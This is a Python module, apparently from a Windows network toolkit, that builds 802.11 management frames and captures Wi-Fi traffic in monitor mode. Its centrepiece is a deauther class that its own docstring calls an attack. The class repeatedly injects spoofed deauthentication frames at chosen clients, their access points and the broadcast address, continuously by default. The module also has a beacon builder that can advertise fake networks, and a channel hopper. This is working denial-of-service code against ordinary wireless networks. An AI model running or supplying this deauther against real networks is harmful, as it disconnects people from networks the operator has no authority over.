"""Wi-Fi 802.11 operations — monitor mode, deauth, injection.

Built on Npcap monitor mode + Native Wifi API for channel control.
Frame formats per IEEE 802.11-2020; deauth/disassoc logic mirrors aireplay-ng.
"""

from __future__ import annotations

import ctypes
import ctypes.wintypes
import os
import struct
import threading
import time
from dataclasses import dataclass, field
from typing import Any, Callable, Optional

from .. import util
from . import wire
from .nativecap import NativeCapture, available as native_available
from .fastsend import NativeSender, available as sender_available


# --------------------------------------------------------------------------- #
# 802.11 constants
# --------------------------------------------------------------------------- #
DOT11_FC0_TYPE_MASK = 0x0C
DOT11_FC0_TYPE_MGT = 0x00
DOT11_FC0_TYPE_CTRL = 0x04
DOT11_FC0_TYPE_DATA = 0x08

DOT11_FC0_SUBTYPE_MASK = 0xF0
# Management subtypes
DOT11_SUBTYPE_ASSOC_REQ = 0x00
DOT11_SUBTYPE_ASSOC_RESP = 0x10
DOT11_SUBTYPE_REASSOC_REQ = 0x20
DOT11_SUBTYPE_REASSOC_RESP = 0x30
DOT11_SUBTYPE_PROBE_REQ = 0x40
DOT11_SUBTYPE_PROBE_RESP = 0x50
DOT11_SUBTYPE_BEACON = 0x80
DOT11_SUBTYPE_ATIM = 0x90
DOT11_SUBTYPE_DISASSOC = 0xA0
DOT11_SUBTYPE_AUTH = 0xB0
DOT11_SUBTYPE_DEAUTH = 0xC0
DOT11_SUBTYPE_ACTION = 0xD0

# Reason codes
REASON_UNSPECIFIED = 1
REASON_AUTH_EXPIRE = 2
REASON_AUTH_LEAVE = 3
REASON_INACTIVITY = 4
REASON_BUSY = 5
REASON_CLASS2_NONAUTH = 6
REASON_CLASS3_NONASSOC = 7
REASON_DISASSOC_LEAVING = 8
REASON_NOT_AUTHED = 9


# --------------------------------------------------------------------------- #
# Native Wifi API (wlanapi.dll) for channel control
# --------------------------------------------------------------------------- #
class _GUID(ctypes.Structure):
    _fields_ = [
        ("Data1", ctypes.c_ulong),
        ("Data2", ctypes.c_ushort),
        ("Data3", ctypes.c_ushort),
        ("Data4", ctypes.c_ubyte * 8),
    ]


class _WLAN_INTERFACE_INFO(ctypes.Structure):
    _fields_ = [
        ("InterfaceGuid", _GUID),
        ("strInterfaceDescription", ctypes.c_wchar * 256),
        ("isState", ctypes.c_int),
    ]


class _WLAN_INTERFACE_INFO_LIST(ctypes.Structure):
    _fields_ = [
        ("dwNumberOfItems", ctypes.c_ulong),
        ("dwIndex", ctypes.c_ulong),
        ("InterfaceInfo", _WLAN_INTERFACE_INFO * 1),  # variable
    ]


# Load wlanapi.dll
_wlanapi = None
if util.is_windows():
    try:
        _wlanapi = ctypes.windll.wlanapi
        _wlanapi.WlanOpenHandle.argtypes = [ctypes.c_ulong, ctypes.c_void_p,
                                             ctypes.POINTER(ctypes.c_ulong),
                                             ctypes.POINTER(ctypes.c_void_p)]
        _wlanapi.WlanOpenHandle.restype = ctypes.c_ulong
        _wlanapi.WlanCloseHandle.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
        _wlanapi.WlanCloseHandle.restype = ctypes.c_ulong
        _wlanapi.WlanEnumInterfaces.argtypes = [ctypes.c_void_p, ctypes.c_void_p,
                                                 ctypes.POINTER(ctypes.POINTER(_WLAN_INTERFACE_INFO_LIST))]
        _wlanapi.WlanEnumInterfaces.restype = ctypes.c_ulong
        _wlanapi.WlanFreeMemory.argtypes = [ctypes.c_void_p]
        _wlanapi.WlanSetInterface.argtypes = [ctypes.c_void_p, ctypes.POINTER(_GUID),
                                               ctypes.c_ulong, ctypes.c_void_p, ctypes.c_void_p]
        _wlanapi.WlanSetInterface.restype = ctypes.c_ulong
        # WlanScan(WLAN_HANDLE, *GUID, *DOT11_SSID, *RAW_DATA, *RAW_DATA)
        _wlanapi.WlanScan.argtypes = [ctypes.c_void_p, ctypes.POINTER(_GUID),
                                       ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p]
        _wlanapi.WlanScan.restype = ctypes.c_ulong
    except Exception:
        _wlanapi = None


WLAN_INTF_OPCODE_CHANNEL = 0x0000000B  # Not directly settable; use WlanScan + connect


def _guid_str(g: "_GUID") -> str:
    """Render a WLAN GUID structure in the usual {...} form."""
    tail = bytes(g.Data4)
    return (
        "{%08X-%04X-%04X-%02X%02X-%s}" % (
            g.Data1, g.Data2, g.Data3,
            tail[0], tail[1],
            "-".join(f"{b:02X}" for b in tail[2:8]),
        )
    )


def _guid_from_str(text: str) -> "_GUID":
    """Parse a GUID string into a _GUID structure."""
    g = _GUID()
    value = (text or "").strip().strip("{}")
    parts = value.split("-")
    if len(parts) != 5:
        raise ValueError(f"invalid GUID: {text!r}")
    g.Data1 = int(parts[0], 16)
    g.Data2 = int(parts[1], 16)
    g.Data3 = int(parts[2], 16)
    tail = bytes.fromhex(parts[3] + parts[4])
    if len(tail) != 8:
        raise ValueError(f"invalid GUID: {text!r}")
    for i, b in enumerate(tail):
        g.Data4[i] = b
    return g


def wlan_get_interfaces() -> list[dict]:
    """Enumerate wireless interfaces via Native Wifi API."""
    if _wlanapi is None:
        return []
    hClient = ctypes.c_void_p()
    dwCurVersion = ctypes.c_ulong()
    if _wlanapi.WlanOpenHandle(2, None, ctypes.byref(dwCurVersion), ctypes.byref(hClient)) != 0:
        return []
    try:
        pIfList = ctypes.POINTER(_WLAN_INTERFACE_INFO_LIST)()
        if _wlanapi.WlanEnumInterfaces(hClient, None, ctypes.byref(pIfList)) != 0:
            return []
        try:
            if not pIfList:
                return []
            count = pIfList.contents.dwNumberOfItems
            # InterfaceInfo is declared as a 1-element array; index through a
            # properly-sized view so more than one adapter is enumerable.
            arr = ctypes.cast(
                ctypes.byref(pIfList.contents.InterfaceInfo),
                ctypes.POINTER(_WLAN_INTERFACE_INFO * count),
            ).contents
            out = []
            for i in range(count):
                iface = arr[i]
                out.append({
                    "guid": _guid_str(iface.InterfaceGuid),
                    "description": iface.strInterfaceDescription,
                    "state": iface.isState,
                })
            return out
        finally:
            _wlanapi.WlanFreeMemory(pIfList)
    finally:
        _wlanapi.WlanCloseHandle(hClient, None)


# --------------------------------------------------------------------------- #
# 802.11 frame builders
# --------------------------------------------------------------------------- #
def _fc(type_: int, subtype: int, flags: int = 0) -> bytes:
    """Frame Control field (2 bytes little-endian).

    ``type_`` and ``subtype`` use the pre-shifted IEEE 802.11 values
    (management=0x00, control=0x04, data=0x08; deauth=0xC0, beacon=0x80).
    """
    fc0 = (type_ & 0x0C) | (subtype & 0xF0)
    return struct.pack("<BB", fc0, flags)


def _mac(b: bytes) -> bytes:
    return b if len(b) == 6 else bytes(6)


def build_deauth(
    src_mac: str,
    dst_mac: str,
    bssid: str,
    reason: int = REASON_AUTH_LEAVE,
    seq: int = 0,
) -> bytes:
    """Build 802.11 Deauthentication frame.

    Frame: FC(2) Dur(2) DA(6) SA(6) BSSID(6) Seq(2) Reason(2)
    """
    eth = bytearray(26)
    eth[0:2] = _fc(DOT11_FC0_TYPE_MGT, DOT11_SUBTYPE_DEAUTH, 0)
    eth[2:4] = struct.pack("<H", 0)  # Duration
    eth[4:10] = wire.mac_to_bytes(dst_mac)    # DA
    eth[10:16] = wire.mac_to_bytes(src_mac)   # SA
    eth[16:22] = wire.mac_to_bytes(bssid)     # BSSID
    eth[22:24] = struct.pack("<H", (seq << 4) & 0xFFF0)  # Seq ctrl
    eth[24:26] = struct.pack("<H", reason)
    return bytes(eth)


def build_disassoc(
    src_mac: str,
    dst_mac: str,
    bssid: str,
    reason: int = REASON_DISASSOC_LEAVING,
    seq: int = 0,
) -> bytes:
    """Build 802.11 Disassociation frame."""
    eth = bytearray(26)
    eth[0:2] = _fc(DOT11_FC0_TYPE_MGT, DOT11_SUBTYPE_DISASSOC, 0)
    eth[2:4] = struct.pack("<H", 0)
    eth[4:10] = wire.mac_to_bytes(dst_mac)
    eth[10:16] = wire.mac_to_bytes(src_mac)
    eth[16:22] = wire.mac_to_bytes(bssid)
    eth[22:24] = struct.pack("<H", (seq << 4) & 0xFFF0)
    eth[24:26] = struct.pack("<H", reason)
    return bytes(eth)


def build_beacon(
    src_mac: str,
    bssid: str,
    ssid: str,
    channel: int = 1,
    seq: int = 0,
) -> bytes:
    """Build minimal Beacon frame."""
    # Fixed params: timestamp(8) beacon_interval(2) cap(2)
    # Tagged params: SSID, Supported Rates, DS Parameter Set (channel)
    ssid_b = ssid.encode("utf-8")
    rates = b"\x82\x84\x8b\x96\x0c\x12\x18\x24"  # 1,2,5.5,11,6,9,12,18 Mbps
    payload = bytearray()
    payload += struct.pack("<Q", int(time.time() * 1_000_000))  # timestamp
    payload += struct.pack("<H", 100)  # beacon interval
    payload += struct.pack("<H", 0x0411)  # capabilities: ESS + Privacy + Short Preamble
    # SSID tag
    payload += bytes([0, len(ssid_b)]) + ssid_b
    # Supported Rates tag
    payload += bytes([1, len(rates)]) + rates
    # DS Parameter Set (channel)
    payload += bytes([3, 1, channel])
    # Frame
    eth = bytearray(24 + len(payload))
    eth[0:2] = _fc(DOT11_FC0_TYPE_MGT, DOT11_SUBTYPE_BEACON, 0)
    eth[2:4] = struct.pack("<H", 0)
    eth[4:10] = b"\xff\xff\xff\xff\xff\xff"  # DA = broadcast
    eth[10:16] = wire.mac_to_bytes(src_mac)
    eth[16:22] = wire.mac_to_bytes(bssid)
    eth[22:24] = struct.pack("<H", (seq << 4) & 0xFFF0)
    eth[24:] = payload
    return bytes(eth)


# --------------------------------------------------------------------------- #
# Wi-Fi deauther
# --------------------------------------------------------------------------- #
@dataclass
class DeauthStats:
    sent: int = 0
    errors: int = 0
    rounds: int = 0
    started: float = field(default_factory=time.time)


class WiFiDeauther:
    """Deauthentication / disassociation attack.

    Uses Npcap in monitor mode for injection. Requires:
    - Compatible Wi-Fi adapter with monitor mode support
    - Npcap installed with "WinPcap API-compatible mode"
    - Administrator privileges
    """

    def __init__(
        self,
        iface_key: str,
        sender: NativeSender,
        bus: Any = None,
        channel: int = 1,
    ):
        self.iface_key = iface_key
        self.sender = sender
        self.bus = bus
        self.channel = channel
        self._seq = 0

        self.targets: list[tuple[str, str, str]] = []  # (client_mac, bssid, reason)
        self.broadcast = True  # also send to ff:ff:ff:ff:ff:ff
        self.interval = 0.1
        self.count = 0  # 0 = continuous

        self.stats = DeauthStats()
        self._thread: Optional[threading.Thread] = None
        self._stop = threading.Event()
        self._running = False

    def add_target(self, client_mac: str, bssid: str, reason: int = REASON_AUTH_LEAVE) -> None:
        """Add a client to deauth. client_mac='ff:ff:ff:ff:ff:ff' for broadcast."""
        mac = util.mac_norm(client_mac)
        bss = util.mac_norm(bssid)
        if len(util.mac_clean(mac)) != 12 or len(util.mac_clean(bss)) != 12:
            return
        self.targets.append((mac, bss, reason))

    def clear_targets(self) -> None:
        self.targets.clear()

    def set_channel(self, channel: int) -> bool:
        """Attempt to set channel via Native Wifi API (limited on Windows)."""
        self.channel = channel
        # On Windows, channel is determined by the association.
        # In monitor mode with Npcap, we can't easily change it programmatically.
        # Best effort: log and user must set manually or via adapter properties.
        if self.bus:
            self.bus.log(f"Wi-Fi channel set to {channel} (may require manual adapter config)", "info")
        return True

    @property
    def running(self) -> bool:
        return self._running and self._thread is not None and self._thread.is_alive()

    def start(self) -> bool:
        if self.running:
            return False
        if not self.targets:
            if self.bus:
                self.bus.log("Wi-Fi deauther: no targets", "error")
            return False
        if not getattr(self.sender, "ok", True):
            if self.bus:
                self.bus.log("Wi-Fi deauther: sender not ready", "error")
            return False

        self._stop.clear()
        self.stats = DeauthStats(started=time.time())
        self._thread = threading.Thread(target=self._run, name="wifi-deauther", daemon=True)
        self._running = True
        self._thread.start()
        if self.bus:
            self.bus.log(f"Wi-Fi deauther started: {len(self.targets)} target(s) on ch {self.channel}", "warn")
        return True

    def stop(self) -> None:
        self._stop.set()
        t = self._thread
        if t and t.is_alive() and t is not threading.current_thread():
            t.join(timeout=2.0)
        self._running = False
        if self.bus:
            self.bus.log("Wi-Fi deauther stopped", "info")

    def _run(self) -> None:
        sent = 0
        try:
            while not self._stop.is_set():
                for client_mac, bssid, reason in list(self.targets):
                    if self._stop.is_set():
                        break
                    # Deauth client -> AP
                    frame = build_deauth(client_mac, bssid, bssid, reason, self._seq)
                    if self.sender.send(frame):
                        self.stats.sent += 1
                    else:
                        self.stats.errors += 1
                    self._seq = (self._seq + 1) & 0xFFF

                    # Deauth AP -> client (for completeness)
                    frame2 = build_deauth(bssid, client_mac, bssid, reason, self._seq)
                    if self.sender.send(frame2):
                        self.stats.sent += 1
                    else:
                        self.stats.errors += 1
                    self._seq = (self._seq + 1) & 0xFFF

                    # Also broadcast deauth
                    if self.broadcast:
                        frame3 = build_deauth(bssid, "ff:ff:ff:ff:ff:ff", bssid, reason, self._seq)
                        if self.sender.send(frame3):
                            self.stats.sent += 1
                        else:
                            self.stats.errors += 1
                        self._seq = (self._seq + 1) & 0xFFF

                sent += 1
                self.stats.rounds += 1
                if self.count and sent >= self.count:
                    break
                if self._stop.wait(self.interval):
                    break
        except Exception as exc:  # pragma: no cover - driver specific
            self.stats.errors += 1
            if self.bus:
                self.bus.log(f"Wi-Fi deauther crashed: {exc}", "error")
        finally:
            self._running = False

    def describe(self) -> dict[str, Any]:
        return {
            "running": self.running,
            "channel": self.channel,
            "targets": [{"client": c, "bssid": b, "reason": r} for c, b, r in self.targets],
            "interval": self.interval,
            "broadcast": self.broadcast,
            "stats": self.stats.__dict__,
        }


# --------------------------------------------------------------------------- #
# Wi-Fi monitor capture (802.11 frames via Npcap)
# --------------------------------------------------------------------------- #
class WiFiMonitor:
    """Capture 802.11 frames in monitor mode.

    Wraps NativeCapture with DLT_IEEE802_11_RADIO (radiotap) or DLT_IEEE802_11.
    """

    DLT_IEEE802_11 = 105
    DLT_IEEE802_11_RADIO = 127

    def __init__(
        self,
        iface_key: str,
        bus: Any = None,
        channel: int = 1,
    ):
        self.iface_key = iface_key
        self.bus = bus
        self.channel = channel
        self._native: Optional[NativeCapture] = None
        self._callback: Optional[Callable[[bytes, float], None]] = None
        self._running = False
        self.stats = {"packets": 0, "bytes": 0, "beacons": 0, "deauths": 0, "probes": 0}

    def set_callback(self, fn: Callable[[bytes, float], None]) -> None:
        self._callback = fn

    def start(self) -> bool:
        if self._running:
            return True
        if not native_available():
            if self.bus:
                self.bus.log("Wi-Fi monitor: Npcap not available", "error")
            return False
        if not util.is_admin():
            if self.bus:
                self.bus.log("Wi-Fi monitor: requires Administrator", "error")
            return False

        self._native = NativeCapture(
            iface_key=self.iface_key,
            bpf="",  # no BPF in monitor mode - get everything
            snaplen=65536,
            buffermb=16,
            timeout_ms=10,
            promisc=True,
            rfmon=True,
        )
        self._native.set_callback(self._handle_raw)
        ok = self._native.start()
        if ok:
            self._running = True
            if self.bus:
                self.bus.log(f"Wi-Fi monitor started on {self.iface_key} ch {self.channel}", "info")
        else:
            if self.bus:
                self.bus.log(f"Wi-Fi monitor failed: {self._native.last_error}", "error")
        return ok

    def stop(self) -> None:
        if self._native:
            self._native.stop()
            self._native = None
        self._running = False

    def _handle_raw(self, raw: bytes, ts: float) -> None:
        self.stats["packets"] += 1
        self.stats["bytes"] += len(raw)

        # Strip the radiotap header when the capture DLT says one is present.
        offset = 0
        dlt = self._native.datalink if self._native else -1
        if dlt == self.DLT_IEEE802_11_RADIO and len(raw) >= 4:
            try:
                offset = struct.unpack_from("<H", raw, 2)[0]
            except struct.error:
                offset = 0
            if offset < 8 or offset > len(raw):
                offset = 0
        body = raw[offset:]

        if len(body) >= 24:
            fc = body[0] | (body[1] << 8)
            subtype = fc & 0xF0
            if subtype == DOT11_SUBTYPE_BEACON:
                self.stats["beacons"] += 1
            elif subtype == DOT11_SUBTYPE_DEAUTH:
                self.stats["deauths"] += 1
            elif subtype in (DOT11_SUBTYPE_PROBE_REQ, DOT11_SUBTYPE_PROBE_RESP):
                self.stats["probes"] += 1
        if self._callback:
            try:
                self._callback(raw, ts)
            except Exception:
                pass


# --------------------------------------------------------------------------- #
# Channel hopper
# --------------------------------------------------------------------------- #
class ChannelHopper:
    """Hop through Wi-Fi channels (1-13 for 2.4GHz, 36-165 for 5GHz).

    On Windows, uses Native Wifi API to trigger scans which forces channel changes.
    """

    CHANNELS_2GHZ = list(range(1, 14))
    CHANNELS_5GHZ = [36, 40, 44, 48, 52, 56, 60, 64, 100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144, 149, 153, 157, 161, 165]

    def __init__(self, iface_guid: str, bus: Any = None, dwell: float = 0.25):
        self.iface_guid = iface_guid
        self.bus = bus
        self.dwell = dwell
        self.channels = self.CHANNELS_2GHZ + self.CHANNELS_5GHZ
        self._thread: Optional[threading.Thread] = None
        self._stop = threading.Event()
        self._running = False
        self.current = 1

    @property
    def running(self) -> bool:
        return self._running and self._thread is not None and self._thread.is_alive()

    def start(self) -> bool:
        if self.running:
            return False
        self._stop.clear()
        self._thread = threading.Thread(target=self._run, name="channel-hopper", daemon=True)
        self._running = True
        self._thread.start()
        return True

    def stop(self) -> None:
        self._stop.set()
        t = self._thread
        if t and t.is_alive() and t is not threading.current_thread():
            t.join(timeout=2.0)
        self._running = False

    def _run(self) -> None:
        idx = 0
        while not self._stop.is_set():
            ch = self.channels[idx % len(self.channels)]
            self.current = ch
            # Trigger a scan on this channel via WlanScan (forces radio to tune)
            if _wlanapi:
                try:
                    hClient = ctypes.c_void_p()
                    dwCurVersion = ctypes.c_ulong()
                    if _wlanapi.WlanOpenHandle(2, None, ctypes.byref(dwCurVersion), ctypes.byref(hClient)) == 0:
                        try:
                            guid = _guid_from_str(self.iface_guid)
                            _wlanapi.WlanScan(hClient, ctypes.byref(guid), None, None, None)
                        finally:
                            _wlanapi.WlanCloseHandle(hClient, None)
                except Exception:
                    pass
            if self._stop.wait(self.dwell):
                break
            idx += 1


__all__ = [
    "build_deauth", "build_disassoc", "build_beacon",
    "WiFiDeauther", "WiFiMonitor", "ChannelHopper",
    "wlan_get_interfaces",
    "REASON_UNSPECIFIED", "REASON_AUTH_EXPIRE", "REASON_AUTH_LEAVE",
    "REASON_INACTIVITY", "REASON_BUSY", "REASON_CLASS2_NONAUTH",
    "REASON_CLASS3_NONASSOC", "REASON_DISASSOC_LEAVING", "REASON_NOT_AUTHED",
]